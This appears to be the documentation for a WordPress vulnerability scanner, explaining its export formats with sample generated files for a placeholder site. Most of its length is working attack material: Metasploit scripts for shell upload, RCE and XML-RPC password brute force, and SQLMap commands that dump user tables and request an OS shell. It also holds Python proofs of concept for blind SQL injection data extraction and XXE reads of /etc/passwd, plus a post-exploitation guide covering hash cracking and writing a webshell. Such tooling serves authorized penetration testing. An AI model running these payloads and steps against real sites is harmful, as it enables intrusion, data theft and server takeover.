# Export Formats Guide

Complete guide to all export formats supported by WADUH Scanner for integration with professional security tools.

---

## Table of Contents

1. [Overview](#overview)
2. [Metasploit Resource Files](#metasploit-resource-files)
3. [SQLMap Commands](#sqlmap-commands)
4. [Nuclei Templates](#nuclei-templates)
5. [Burp Suite Import](#burp-suite-import)
6. [OWASP ZAP Session](#owasp-zap-session)
7. [Proof-of-Concept Scripts](#proof-of-concept-scripts)
8. [Standard Reports](#standard-reports)
9. [Custom Wordlists](#custom-wordlists)
10. [Usage Examples](#usage-examples)

---

## Overview

### Export Format Matrix

```
┌────────────────────────────────────────────────────────────────┐
│                WADUH Export Ecosystem                          │
├────────────────────────────────────────────────────────────────┤
│                                                                │
│              ┌─────────────────┐                               │
│              │  WADUH Scanner  │                               │
│              └────────┬────────┘                               │
│                       │                                        │
│         ┌─────────────┼─────────────┐                          │
│         │             │             │                          │
│    ┌────▼────┐   ┌────▼────┐  ┌────▼────┐                     │
│    │Standard │   │  Tool   │  │ Custom  │                     │
│    │ Reports │   │ Exports │  │  PoCs   │                     │
│    └────┬────┘   └────┬────┘  └────┬────┘                     │
│         │             │            │                          │
│    ┌────▼────┐   ┌────▼────────────▼────────┐                 │
│    │ • JSON  │   │ • Metasploit (.rc)       │                 │
│    │ • TXT   │   │ • SQLMap (.txt)          │                 │
│    │ • Guide │   │ • Nuclei (.yaml)         │                 │
│    │         │   │ • Burp Suite (.xml)      │                 │
│    └─────────┘   │ • OWASP ZAP (.xml)       │                 │
│                  │ • Python PoCs (.py)      │                 │
│                  └──────────────────────────┘                 │
│                                                                │
└────────────────────────────────────────────────────────────────┘
```

### Supported Export Formats

| Format | Flag | File Type | Use Case | Complexity |
|--------|------|-----------|----------|------------|
| **Metasploit** | `--export-metasploit` | `.rc` | Automated exploitation | Medium |
| **SQLMap** | `--export-sqlmap` | `.txt` | SQL injection testing | Easy |
| **Nuclei** | `--export-nuclei` | `.yaml` | Vulnerability scanning | Medium |
| **Burp Suite** | `--export-burp` | `.xml` | Manual testing | Easy |
| **OWASP ZAP** | `--export-zap` | `.xml` | Automated scanning | Easy |
| **PoC Scripts** | `--generate-pocs` | `.py` | Custom exploitation | Easy |
| **JSON Report** | Default | `.json` | Programmatic analysis | Easy |
| **TXT Report** | Default | `.txt` | Human-readable | Easy |
| **Exploitation Guide** | Default | `.txt` | Step-by-step manual | Easy |
| **Custom Wordlist** | `--generate-wordlist` | `.txt` | Fuzzing/Bruteforce | Easy |

---

## Metasploit Resource Files

### Overview

```
Purpose: Automate exploitation using Metasploit Framework
Format: .rc (Resource) file
Language: Metasploit commands
Complexity: Medium
Requires: Metasploit Framework installed
```

### Generated Content

**Metasploit RC File Structure:**

```ruby
# WADUH Generated Metasploit Resource File
# Target: https://target.com
# Generated: 2024-01-15 14:30:22 UTC
# WordPress Version: 6.1.1

# ============================================
# WORKSPACE SETUP
# ============================================
workspace -a target_com
workspace target_com

# ============================================
# HOST INFORMATION
# ============================================
hosts -a 192.168.1.100 -n target.com

# ============================================
# VULNERABILITY: SQL Injection
# ============================================
# Location: /wp-json/api/v1/search?id=1
# CVSS: 9.1 (Critical)
# Type: Time-Based Blind SQLi

use auxiliary/scanner/http/blind_sql_query
set RHOSTS target.com
set RPORT 443
set SSL true
set TARGETURI /wp-json/api/v1/search
set METHOD GET
set PARAM id
set PAYLOAD ' AND SLEEP(5)--
run

# ============================================
# VULNERABILITY: WordPress Core - Outdated
# ============================================
# Version: 6.1.1
# CVEs: CVE-2023-XXXXX, CVE-2023-YYYYY

use exploit/unix/webapp/wp_admin_shell_upload
set RHOSTS target.com
set RPORT 443
set SSL true
set TARGETURI /
set USERNAME admin
set PASSWORD [password]
check

# ============================================
# VULNERABILITY: Vulnerable Plugin
# ============================================
# Plugin: contact-form-7 v5.6
# CVE: CVE-2023-ZZZZZ

use exploit/unix/webapp/wp_contact_form_7_rce
set RHOSTS target.com
set RPORT 443
set SSL true
check

# ============================================
# USER ENUMERATION
# ============================================
# Found users: admin, editor, author

use auxiliary/scanner/http/wordpress_login_enum
set RHOSTS target.com
set RPORT 443
set SSL true
set USER_FILE /path/to/users.txt
set PASS_FILE /path/to/passwords.txt
run

# ============================================
# XMLRPC EXPLOITATION
# ============================================

use auxiliary/scanner/http/wordpress_xmlrpc_login
set RHOSTS target.com
set RPORT 443
set SSL true
set USERNAME admin
set PASS_FILE /usr/share/wordlists/rockyou.txt
run

# ============================================
# NOTES
# ============================================
# [+] Critical vulnerabilities found: 2
# [+] High severity issues: 3
# [!] Manual verification recommended
# [!] Update WordPress to latest version
# [!] Disable XMLRPC if not needed
```

### Usage

```bash
# Launch Metasploit with RC file
msfconsole -r waduh_target_metasploit_20240115_143022.rc

# Or load within Metasploit
msf6 > resource waduh_target_metasploit_20240115_143022.rc

# Check results
msf6 > sessions -l
msf6 > loot
msf6 > creds
```

### Customization

```bash
# Edit RC file before running
nano waduh_target_metasploit_20240115_143022.rc

# Add credentials
# Modify payloads
# Add custom modules
# Set advanced options
```

---

## SQLMap Commands

### Overview

```
Purpose: Automated SQL injection exploitation
Format: .txt file with SQLMap commands
Language: Bash commands
Complexity: Easy
Requires: SQLMap installed
```

### Generated Content

**SQLMap Commands File:**

```bash
#!/bin/bash
# WADUH Generated SQLMap Commands
# Target: https://target.com
# Generated: 2024-01-15 14:30:22 UTC

# ============================================
# SQL INJECTION #1 - Time-Based Blind
# ============================================
# Location: /wp-json/api/v1/search?id=1
# Type: Time-Based Blind
# CVSS: 9.1 (Critical)
# Confidence: High

echo "[*] Testing SQL Injection in /wp-json/api/v1/search?id=1"

# Basic test
sqlmap -u "https://target.com/wp-json/api/v1/search?id=1" \
  --batch \
  --random-agent \
  --level=2 \
  --risk=2

# Enumerate databases
sqlmap -u "https://target.com/wp-json/api/v1/search?id=1" \
  --batch \
  --dbs

# Enumerate tables in wordpress database
sqlmap -u "https://target.com/wp-json/api/v1/search?id=1" \
  --batch \
  -D wordpress \
  --tables

# Dump wp_users table
sqlmap -u "https://target.com/wp-json/api/v1/search?id=1" \
  --batch \
  -D wordpress \
  -T wp_users \
  --dump

# Get shell (if possible)
sqlmap -u "https://target.com/wp-json/api/v1/search?id=1" \
  --batch \
  --os-shell

# ============================================
# SQL INJECTION #2 - Error-Based
# ============================================
# Location: /?p=1
# Type: Error-Based
# CVSS: 8.8 (High)
# Confidence: High

echo "[*] Testing SQL Injection in /?p=1"

sqlmap -u "https://target.com/?p=1" \
  --batch \
  --technique=E \
  --dbs

# ============================================
# ADVANCED OPTIONS
# ============================================

# With authentication cookie
sqlmap -u "https://target.com/wp-json/api/v1/search?id=1" \
  --batch \
  --cookie="wordpress_logged_in=xxxxx" \
  --dbs

# With POST data
sqlmap -u "https://target.com/wp-admin/admin-ajax.php" \
  --batch \
  --data="action=search&query=test&id=1" \
  --dbs

# Tamper scripts for WAF bypass
sqlmap -u "https://target.com/wp-json/api/v1/search?id=1" \
  --batch \
  --tamper=space2comment,between \
  --dbs

# Save session
sqlmap -u "https://target.com/wp-json/api/v1/search?id=1" \
  --batch \
  --flush-session \
  --dbs \
  -s session.txt

# ============================================
# NOTES
# ============================================
# [!] Always get permission before testing
# [!] Use --batch for non-interactive mode
# [!] Increase --level and --risk for thorough testing
# [!] Use --threads for faster enumeration (be careful)
```

### Usage

```bash
# Make executable
chmod +x waduh_target_sqlmap_20240115_143022.txt

# Run all commands
bash waduh_target_sqlmap_20240115_143022.txt

# Or copy individual commands
cat waduh_target_sqlmap_20240115_143022.txt

# Run specific test
sqlmap -u "https://target.com/wp-json/api/v1/search?id=1" --batch --dbs
```

---

## Nuclei Templates

### Overview

```
Purpose: Automated vulnerability scanning with Nuclei
Format: .yaml template file
Language: YAML
Complexity: Medium
Requires: Nuclei scanner installed
```

### Generated Content

**Nuclei Template Example:**

```yaml
id: waduh-target-com-scan

info:
  name: WADUH WordPress Security Scan - target.com
  author: waduh-scanner
  severity: high
  description: |
    WordPress vulnerabilities detected by WADUH Scanner v3.0
    Target: https://target.com
    Scan Date: 2024-01-15 14:30:22 UTC
    WordPress Version: 6.1.1
  reference:
    - https://github.com/Masriyan/Waduh
  tags: wordpress,waduh,cve,sqli,xss

# ============================================
# SQL INJECTION TESTS
# ============================================

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-json/api/v1/search?id=1' AND SLEEP(5)--"
      - "{{BaseURL}}/?p=1'"

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - 'duration>=5'
        condition: or

      - type: word
        words:
          - "SQL syntax"
          - "mysql_fetch"
          - "mysqli_query"
        part: body
        condition: or

    extractors:
      - type: regex
        regex:
          - "SQL.*error"
          - "mysql.*error"
        part: body

  # ============================================
  # OUTDATED WORDPRESS VERSION
  # ============================================

  - method: GET
    path:
      - "{{BaseURL}}/"
      - "{{BaseURL}}/readme.html"

    matchers-condition: or
    matchers:
      - type: regex
        regex:
          - 'WordPress 6\\.1\\.1'
          - 'Version 6\\.1\\.1'
        part: body

      - type: word
        words:
          - "generator\" content=\"WordPress 6.1.1"
        part: body

  # ============================================
  # XMLRPC ENABLED
  # ============================================

  - method: POST
    path:
      - "{{BaseURL}}/xmlrpc.php"

    headers:
      Content-Type: "text/xml"

    body: |
      <?xml version="1.0"?>
      <methodCall>
        <methodName>system.listMethods</methodName>
      </methodCall>

    matchers:
      - type: word
        words:
          - "methodResponse"
          - "system.multicall"
        condition: and
        part: body

      - type: status
        status:
          - 200

  # ============================================
  # SENSITIVE FILES
  # ============================================

  - method: GET
    path:
      - "{{BaseURL}}/wp-config.php.bak"
      - "{{BaseURL}}/.env"
      - "{{BaseURL}}/backup.sql"
      - "{{BaseURL}}/.git/config"

    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - "DB_NAME"
          - "DB_PASSWORD"
          - "AWS_ACCESS_KEY"
          - "repository"
        part: body
        condition: or

  # ============================================
  # USER ENUMERATION
  # ============================================

  - method: GET
    path:
      - "{{BaseURL}}/wp-json/wp/v2/users"
      - "{{BaseURL}}/?author=1"

    matchers:
      - type: word
        words:
          - '"slug":'
          - '"name":'
          - "/author/"
        part: body
        condition: or

      - type: status
        status:
          - 200

  # ============================================
  # VULNERABLE PLUGINS
  # ============================================

  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/contact-form-7/readme.txt"

    matchers:
      - type: regex
        regex:
          - 'Stable tag: 5\\.6'
        part: body

      - type: status
        status:
          - 200

# ============================================
# METADATA
# ============================================

metadata:
  waduh_version: "3.0"
  scan_timestamp: "2024-01-15T14:30:22Z"
  target_url: "https://target.com"
  wordpress_version: "6.1.1"
  vulnerabilities_found: 5
  critical_count: 2
  high_count: 1
  medium_count: 2
```

### Usage

```bash
# Run Nuclei with generated template
nuclei -t waduh_target_nuclei_20240115_143022.yaml -u https://target.com

# Run with output
nuclei -t waduh_target_nuclei_20240115_143022.yaml \
  -u https://target.com \
  -o nuclei_results.txt

# Run with multiple templates
nuclei -t waduh_target_nuclei_20240115_143022.yaml \
  -t ~/nuclei-templates/ \
  -u https://target.com

# Run with JSON output
nuclei -t waduh_target_nuclei_20240115_143022.yaml \
  -u https://target.com \
  -json -o results.json

# Run with webhook notification
nuclei -t waduh_target_nuclei_20240115_143022.yaml \
  -u https://target.com \
  -webhook-url https://hooks.slack.com/your/webhook
```

---

## Burp Suite Import

### Overview

```
Purpose: Import findings into Burp Suite for manual testing
Format: .xml file
Language: XML (Burp format)
Complexity: Easy
Requires: Burp Suite Pro
```

### Generated Content

**Burp Suite XML Structure:**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<issues burpVersion="2023.10.1" exportTime="2024-01-15T14:30:22">

  <!-- SQL Injection Finding -->
  <issue>
    <serialNumber>1</serialNumber>
    <type>SQL Injection</type>
    <name>SQL Injection - Time-Based Blind</name>
    <host ip="192.168.1.100">https://target.com</host>
    <path>/wp-json/api/v1/search</path>
    <location>https://target.com/wp-json/api/v1/search?id=1</location>
    <severity>High</severity>
    <confidence>Certain</confidence>
    <issueBackground>
      <![CDATA[
        SQL injection vulnerabilities arise when user-controllable data is
        incorporated into database SQL queries in an unsafe manner.
      ]]>
    </issueBackground>
    <remediationBackground>
      <![CDATA[
        Use prepared statements (parameterized queries) for all database queries.
        Implement input validation and sanitization.
      ]]>
    </remediationBackground>
    <issueDetail>
      <![CDATA[
        The 'id' parameter appears to be vulnerable to time-based blind SQL injection.
        Response delayed 5.2 seconds with payload: ' AND SLEEP(5)--
        CVSS Score: 9.1 (Critical)
        Detected by: WADUH Scanner v3.0
      ]]>
    </issueDetail>
    <vulnerabilityClassifications>
      <cwe>89</cwe>
      <cvss score="9.1" vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"/>
    </vulnerabilityClassifications>
    <requestResponse>
      <request base64="true">
        <![CDATA[R0VUIC93cC1qc29uL2FwaS92MS9zZWFyY2g/aWQ9MScgQU5EIFNMRUVQKDUpLS0...]]>
      </request>
      <response base64="true">
        <![CDATA[SFRUUC8xLjEgMjAwIE9LDQpDb250ZW50LVR5cGU6IGFwcGxpY2F0aW9uL2pzb24...]]>
      </response>
    </requestResponse>
  </issue>

  <!-- XSS Finding -->
  <issue>
    <serialNumber>2</serialNumber>
    <type>Cross-site scripting (reflected)</type>
    <name>Reflected XSS in Search Parameter</name>
    <host ip="192.168.1.100">https://target.com</host>
    <path>/</path>
    <location>https://target.com/?s=test</location>
    <severity>Medium</severity>
    <confidence>Firm</confidence>
    <issueDetail>
      <![CDATA[
        The 's' parameter is reflected in the response without proper encoding.
        Payload: <script>alert(1)</script>
        CVSS Score: 6.1 (Medium)
      ]]>
    </issueDetail>
  </issue>

  <!-- Information Disclosure -->
  <issue>
    <serialNumber>3</serialNumber>
    <type>Information disclosure</type>
    <name>WordPress Version Disclosure</name>
    <host ip="192.168.1.100">https://target.com</host>
    <path>/</path>
    <location>https://target.com/</location>
    <severity>Low</severity>
    <confidence>Certain</confidence>
    <issueDetail>
      <![CDATA[
        WordPress version 6.1.1 is exposed in meta generator tag.
        This version has 3 known CVEs.
      ]]>
    </issueDetail>
  </issue>

</issues>
```

### Usage

```bash
# Import in Burp Suite Pro
1. Open Burp Suite
2. Go to Target tab
3. Right-click on target
4. Select "Import scan results"
5. Choose waduh_target_burp_20240115_143022.xml
6. Review imported issues in "Issue activity"
```

---

## OWASP ZAP Session

### Overview

```
Purpose: Import scan configuration into OWASP ZAP
Format: .xml session file
Language: XML (ZAP format)
Complexity: Easy
Requires: OWASP ZAP installed
```

### Generated Content

**ZAP Session XML:**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<session version="2.11.1" type="protected">
  <sessionName>WADUH Scan - target.com</sessionName>
  <sessionDesc>WordPress Security Scan by WADUH v3.0</sessionDesc>

  <!-- Context Definition -->
  <contexts>
    <context>
      <name>target.com</name>
      <desc>WADUH detected WordPress installation</desc>
      <inscope>true</inscope>
      <incRegexes>
        <incRegex>https://target\.com.*</incRegex>
      </incRegexes>
      <tech>
        <include>WordPress</include>
        <include>PHP</include>
        <include>MySQL</include>
      </tech>
      <urlParser>
        <class>org.zaproxy.zap.model.StandardParameterParser</class>
      </urlParser>
      <postParser>
        <class>org.zaproxy.zap.model.StandardParameterParser</class>
      </postParser>
    </context>
  </contexts>

  <!-- Scan Policy -->
  <policy>
    <name>WADUH-WordPress-Scan</name>
    <desc>Optimized for WordPress vulnerabilities</desc>
    <threshold>MEDIUM</threshold>
    <strength>HIGH</strength>

    <!-- Active Scan Rules -->
    <scanner>
      <id>40018</id> <!-- SQL Injection -->
      <name>SQL Injection</name>
      <enabled>true</enabled>
      <level>HIGH</level>
    </scanner>

    <scanner>
      <id>40012</id> <!-- XSS Reflected -->
      <name>Cross Site Scripting (Reflected)</name>
      <enabled>true</enabled>
      <level>HIGH</level>
    </scanner>

    <scanner>
      <id>40014</id> <!-- XSS Persistent -->
      <name>Cross Site Scripting (Persistent)</name>
      <enabled>true</enabled>
      <level>HIGH</level>
    </scanner>

    <scanner>
      <id>40032</id> <!-- .env Information Leak -->
      <name>.env Information Leak</name>
      <enabled>true</enabled>
      <level>HIGH</level>
    </scanner>
  </policy>

  <!-- Site Tree -->
  <siteTree>
    <site name="https://target.com" start="2024-01-15T14:30:22">

      <!-- Home Page -->
      <node name="GET:/" method="GET" code="200">
        <url>https://target.com/</url>
        <alert>
          <pluginid>10049</pluginid>
          <alertname>WordPress Version Disclosure</alertname>
          <riskcode>1</riskcode> <!-- Low -->
          <confidence>3</confidence> <!-- High -->
          <desc>WordPress version 6.1.1 detected</desc>
        </alert>
      </node>

      <!-- Vulnerable Endpoint -->
      <node name="GET:/wp-json/api/v1/search" method="GET" code="200">
        <url>https://target.com/wp-json/api/v1/search?id=1</url>
        <alert>
          <pluginid>40018</pluginid>
          <alertname>SQL Injection - Time-Based</alertname>
          <riskcode>3</riskcode> <!-- High -->
          <confidence>3</confidence> <!-- High -->
          <desc>Time-based blind SQL injection detected</desc>
          <solution>Use prepared statements</solution>
          <reference>https://owasp.org/www-community/attacks/SQL_Injection</reference>
        </alert>
      </node>

      <!-- XMLRPC -->
      <node name="POST:/xmlrpc.php" method="POST" code="200">
        <url>https://target.com/xmlrpc.php</url>
        <alert>
          <pluginid>10095</pluginid>
          <alertname>XMLRPC Enabled</alertname>
          <riskcode>2</riskcode> <!-- Medium -->
          <confidence>3</confidence> <!-- High -->
          <desc>XMLRPC endpoint is accessible</desc>
        </alert>
      </node>

    </site>
  </siteTree>

</session>
```

### Usage

```bash
# Import in OWASP ZAP GUI
1. Open ZAP
2. File → Open Session
3. Select waduh_target_zap_20240115_143022.xml
4. Review imported sites and alerts

# Or use ZAP CLI
zap.sh -session waduh_target_zap_20240115_143022.xml \
  -cmd \
  -quickurl https://target.com \
  -quickout zap_report.html
```

---

## Proof-of-Concept Scripts

### Overview

```
Purpose: Ready-to-run Python exploitation scripts
Format: .py Python scripts
Language: Python 3
Complexity: Easy-Medium
Requires: Python 3, requests library
```

### Generated PoC Examples

#### 1. SQL Injection PoC

**poc_sqli_timebased_20240115_143022.py:**

```python
#!/usr/bin/env python3
"""
WADUH Generated Proof-of-Concept
Vulnerability: SQL Injection - Time-Based Blind
Target: https://target.com
Endpoint: /wp-json/api/v1/search?id=1
CVSS: 9.1 (Critical)
Generated: 2024-01-15 14:30:22 UTC

AUTHORIZED USE ONLY
"""

import requests
import time
import sys

# Configuration
TARGET_URL = "https://target.com/wp-json/api/v1/search"
PARAMETER = "id"
SLEEP_TIME = 5

# Payloads
PAYLOADS = [
    "1' AND SLEEP(5)--",
    "1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
    "1' OR SLEEP(5)--",
]

def test_sqli_timebased():
    """Test for time-based blind SQL injection"""
    print("[*] WADUH SQL Injection PoC")
    print(f"[*] Target: {TARGET_URL}")
    print("[*] Testing time-based blind SQL injection...\n")

    for payload in PAYLOADS:
        print(f"[*] Trying payload: {payload}")

        # Send request with payload
        start_time = time.time()
        try:
            response = requests.get(
                TARGET_URL,
                params={PARAMETER: payload},
                timeout=10,
                verify=False
            )
            elapsed = time.time() - start_time

            print(f"    Response time: {elapsed:.2f} seconds")

            if elapsed >= SLEEP_TIME - 0.5:
                print(f"    [!] VULNERABLE! Delay detected.")
                print(f"    [+] SQL Injection confirmed")
                print(f"\n[*] Exploit successful!")
                return True
            else:
                print(f"    [-] No delay detected")

        except requests.exceptions.Timeout:
            print(f"    [!] Request timed out (likely vulnerable)")
            return True
        except Exception as e:
            print(f"    [!] Error: {e}")

        print()

    print("[-] No SQL injection detected")
    return False

def exploit_sqli():
    """Exploit SQL injection to extract data"""
    print("\n[*] Starting exploitation phase...")
    print("[*] Extracting database name...")

    # Example: Extract database name character by character
    database_name = ""
    for position in range(1, 20):
        for char_code in range(97, 123):  # a-z
            char = chr(char_code)
            payload = f"1' AND IF(SUBSTRING(DATABASE(),{position},1)='{char}',SLEEP(5),0)--"

            start_time = time.time()
            try:
                requests.get(
                    TARGET_URL,
                    params={PARAMETER: payload},
                    timeout=10,
                    verify=False
                )
                elapsed = time.time() - start_time

                if elapsed >= 4.5:
                    database_name += char
                    print(f"[+] Database name: {database_name}")
                    break
            except:
                pass

    print(f"\n[+] Database name: {database_name}")
    return database_name

if __name__ == "__main__":
    print("="*60)
    print(" WADUH SQL Injection Proof-of-Concept")
    print(" AUTHORIZED USE ONLY")
    print("="*60)

    # Disable SSL warnings
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

    # Test vulnerability
    if test_sqli_timebased():
        # Exploit
        choice = input("\n[?] Attempt to exploit? (y/n): ")
        if choice.lower() == 'y':
            exploit_sqli()
    else:
        sys.exit(1)
```

#### 2. XXE Vulnerability PoC

**poc_xxe_20240115_143022.py:**

```python
#!/usr/bin/env python3
"""
WADUH Generated Proof-of-Concept
Vulnerability: XML External Entity (XXE) Injection
Target: https://target.com
Endpoint: /xmlrpc.php
CVSS: 8.6 (High)
Generated: 2024-01-15 14:30:22 UTC
"""

import requests

TARGET_URL = "https://target.com/xmlrpc.php"

# XXE Payloads
XXE_PAYLOADS = [
    # Read /etc/passwd
    """<?xml version="1.0"?>
    <!DOCTYPE foo [
      <!ELEMENT foo ANY >
      <!ENTITY xxe SYSTEM "file:///etc/passwd" >
    ]>
    <foo>&xxe;</foo>""",

    # PHP wrapper
    """<?xml version="1.0"?>
    <!DOCTYPE foo [
      <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
    ]>
    <foo>&xxe;</foo>""",
]

def test_xxe():
    """Test for XXE vulnerability"""
    print("[*] WADUH XXE Injection PoC")
    print(f"[*] Target: {TARGET_URL}\n")

    for i, payload in enumerate(XXE_PAYLOADS, 1):
        print(f"[*] Testing payload {i}...")

        try:
            response = requests.post(
                TARGET_URL,
                data=payload,
                headers={"Content-Type": "text/xml"},
                verify=False,
                timeout=10
            )

            # Check for file contents in response
            if "root:" in response.text or "daemon:" in response.text:
                print("[!] VULNERABLE! File contents detected:")
                print(response.text[:500])
                return True
            else:
                print("[-] No XXE detected")

        except Exception as e:
            print(f"[!] Error: {e}")
        print()

    return False

if __name__ == "__main__":
    import urllib3
    urllib3.disable_warnings()
    test_xxe()
```

### Usage

```bash
# Make executable
chmod +x poc_*.py

# Run SQLi PoC
python3 poc_sqli_timebased_20240115_143022.py

# Run XXE PoC
python3 poc_xxe_20240115_143022.py

# All PoCs
for poc in poc_*.py; do
    echo "[*] Running $poc"
    python3 "$poc"
    echo "---"
done
```

---

## Standard Reports

### JSON Report

**Structure:**

```json
{
  "target": "https://target.com",
  "scan_timestamp": "2024-01-15T14:30:22Z",
  "waduh_version": "3.0",
  "wordpress_version": "6.1.1",

  "summary": {
    "total_vulnerabilities": 8,
    "critical": 2,
    "high": 2,
    "medium": 3,
    "low": 1,
    "total_endpoints": 45,
    "detected_plugins": 5,
    "detected_themes": 1
  },

  "vulnerabilities": [
    {
      "id": "vuln-001",
      "title": "SQL Injection - Time-Based Blind",
      "description": "Parameter 'id' vulnerable to time-based SQL injection",
      "severity": "critical",
      "cvss_score": 9.1,
      "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
      "confidence": "high",
      "location": "/wp-json/api/v1/search?id=1",
      "evidence": "Response delayed 5.2 seconds with payload",
      "exploit_available": true,
      "remediation": "Use prepared statements",
      "cwe": "CWE-89",
      "timestamp": "2024-01-15T14:30:45Z"
    }
  ],

  "info_leaks": [...],
  "security_issues": [...],
  "detected_plugins": [...],
  "detected_themes": [...],
  "endpoints": [...]
}
```

### TXT Report

**Example:**

```
============================================================
WADUH SECURITY REPORT
============================================================
Target:     https://target.com
Scan Date:  2024-01-15 14:30:22 UTC
Version:    WADUH v3.0
WordPress:  6.1.1
============================================================

EXECUTIVE SUMMARY
------------------------------------------------------------
Total Vulnerabilities:    8
  - Critical:             2
  - High:                 2
  - Medium:               3
  - Low:                  1

Risk Level: CRITICAL

============================================================
CRITICAL VULNERABILITIES
============================================================

[1] SQL Injection - Time-Based Blind
    Location:   /wp-json/api/v1/search?id=1
    CVSS:       9.1 (Critical)
    Confidence: High

    Description:
    The 'id' parameter is vulnerable to time-based blind SQL
    injection. An attacker can extract sensitive data from the
    database including user credentials.

    Evidence:
    Response delayed 5.2 seconds with payload: ' AND SLEEP(5)--

    Remediation:
    - Use prepared statements for all database queries
    - Implement input validation and sanitization
    - Enable Web Application Firewall (WAF)

    References:
    - CWE-89: SQL Injection
    - OWASP Top 10: A03:2021 – Injection

[2] Outdated WordPress Core Version
    Version:    6.1.1
    CVSS:       9.8 (Critical)

    Known CVEs:
    - CVE-2023-XXXXX: Remote Code Execution
    - CVE-2023-YYYYY: Privilege Escalation

    Remediation:
    - Update WordPress to version 6.4.2 or latest

============================================================
HIGH SEVERITY VULNERABILITIES
============================================================
...
```

### Exploitation Guide

**Example:**

```
============================================================
WADUH EXPLOITATION GUIDE
Target: https://target.com
============================================================

TABLE OF CONTENTS
------------------------------------------------------------
1. Executive Summary
2. Vulnerability Details
3. Step-by-Step Exploitation
4. Post-Exploitation
5. Remediation
6. References

============================================================
1. EXECUTIVE SUMMARY
============================================================

This guide provides step-by-step instructions for exploiting
the vulnerabilities discovered by WADUH Scanner.

Critical Findings:
- SQL Injection (CVSS 9.1)
- Outdated WordPress (CVSS 9.8)

============================================================
2. VULNERABILITY DETAILS
============================================================

[VULN-001] SQL Injection - Time-Based Blind
------------------------------------------------------------
Location:   /wp-json/api/v1/search?id=1
Type:       Time-Based Blind SQLi
CVSS:       9.1 (Critical)
Impact:     Database access, data exfiltration

Technical Details:
The application fails to properly sanitize the 'id' parameter
before including it in a SQL query. This allows an attacker
to inject malicious SQL code.

Vulnerable Code (estimated):
  $id = $_GET['id'];
  $query = "SELECT * FROM posts WHERE id = '$id'";

============================================================
3. STEP-BY-STEP EXPLOITATION
============================================================

[Method 1] Manual Exploitation
------------------------------------------------------------

Step 1: Verify Vulnerability
$ curl "https://target.com/wp-json/api/v1/search?id=1' AND SLEEP(5)--"

Expected: Response delays ~5 seconds

Step 2: Extract Database Name
$ curl "https://target.com/wp-json/api/v1/search?id=1' AND IF(SUBSTRING(DATABASE(),1,1)='w',SLEEP(5),0)--"

Step 3: Continue character by character...

[Method 2] Automated with SQLMap
------------------------------------------------------------

$ sqlmap -u "https://target.com/wp-json/api/v1/search?id=1" \
  --batch --dbs

$ sqlmap -u "https://target.com/wp-json/api/v1/search?id=1" \
  --batch -D wordpress -T wp_users --dump

[Method 3] Using WADUH-Generated PoC
------------------------------------------------------------

$ python3 poc_sqli_timebased_20240115_143022.py

============================================================
4. POST-EXPLOITATION
============================================================

After successful SQL injection:

1. Dump wp_users table
   - Extract password hashes
   - Use hashcat to crack: hashcat -m 400 hashes.txt wordlist.txt

2. Dump wp_options
   - Find admin email
   - Extract API keys

3. Check privileges
   - Attempt to read files: LOAD_FILE('/etc/passwd')
   - Attempt to write webshell: SELECT INTO OUTFILE

============================================================
5. REMEDIATION
============================================================

Immediate Actions:
1. Update WordPress to latest version
2. Patch vulnerable parameter with prepared statements
3. Enable Web Application Firewall
4. Review application logs for exploitation attempts

Long-term:
1. Implement security code review process
2. Enable security headers
3. Regular security audits
4. Security training for developers

============================================================
6. REFERENCES
============================================================

- OWASP SQL Injection: https://owasp.org/www-community/attacks/SQL_Injection
- CWE-89: https://cwe.mitre.org/data/definitions/89.html
- WordPress Security: https://wordpress.org/support/article/hardening-wordpress/
```

---

## Custom Wordlists

### Overview

```
Purpose: Generate targeted wordlists for fuzzing/bruteforce
Format: .txt (one entry per line)
Language: Plain text
Complexity: Easy
```

### Generated Content

**waduh_target_wordlist_20240115_143022.txt:**

```
# WADUH Generated Custom Wordlist
# Target: https://target.com
# Extracted from site content, plugins, themes, and endpoints

# WordPress Admin Paths
wp-admin
wp-login.php
wp-admin/admin-ajax.php
wp-admin/admin-post.php

# Detected Plugins
contact-form-7
wordfence
yoast-seo
elementor
woocommerce

# Plugin Paths
wp-content/plugins/contact-form-7
wp-content/plugins/wordfence
wp-content/plugins/yoast-seo

# Themes
twentytwenty
twentytwentyone
custom-theme

# REST API Endpoints
wp-json/wp/v2/posts
wp-json/wp/v2/users
wp-json/wp/v2/comments
wp-json/contact-form-7/v1/contact-forms

# Usernames (enumerated)
admin
editor
author

# Common Backup Patterns
backup
wp-backup
database
dump
export

# Custom Keywords from Site
company-name
product-name
specific-terms
...
```

### Usage

```bash
# Use with ffuf
ffuf -w waduh_target_wordlist_20240115_143022.txt \
  -u https://target.com/FUZZ

# Use with gobuster
gobuster dir \
  -u https://target.com \
  -w waduh_target_wordlist_20240115_143022.txt

# Use with wfuzz
wfuzz -w waduh_target_wordlist_20240115_143022.txt \
  https://target.com/FUZZ

# Combine with other wordlists
cat waduh_target_wordlist_20240115_143022.txt \
    /usr/share/wordlists/dirb/common.txt \
    > combined_wordlist.txt
```

---

## Usage Examples

### Complete Export Workflow

```bash
# Generate all exports
python waduh_v3.py \
  -u https://target.com \
  --deep \
  --advanced \
  --wpscan-token YOUR_TOKEN \
  --export-metasploit \
  --export-sqlmap \
  --export-nuclei \
  --export-burp \
  --export-zap \
  --generate-pocs \
  --generate-wordlist \
  --cvss-scoring \
  -o ./complete_export \
  -v

# Review generated files
ls -lh ./complete_export/

# Output:
# waduh_target_metasploit_20240115_143022.rc
# waduh_target_sqlmap_20240115_143022.txt
# waduh_target_nuclei_20240115_143022.yaml
# waduh_target_burp_20240115_143022.xml
# waduh_target_zap_20240115_143022.xml
# poc_sqli_timebased_20240115_143022.py
# poc_xxe_20240115_143022.py
# waduh_target_wordlist_20240115_143022.txt
# waduh_target_full_report_20240115_143022.json
# waduh_target_endpoints_20240115_143022.json
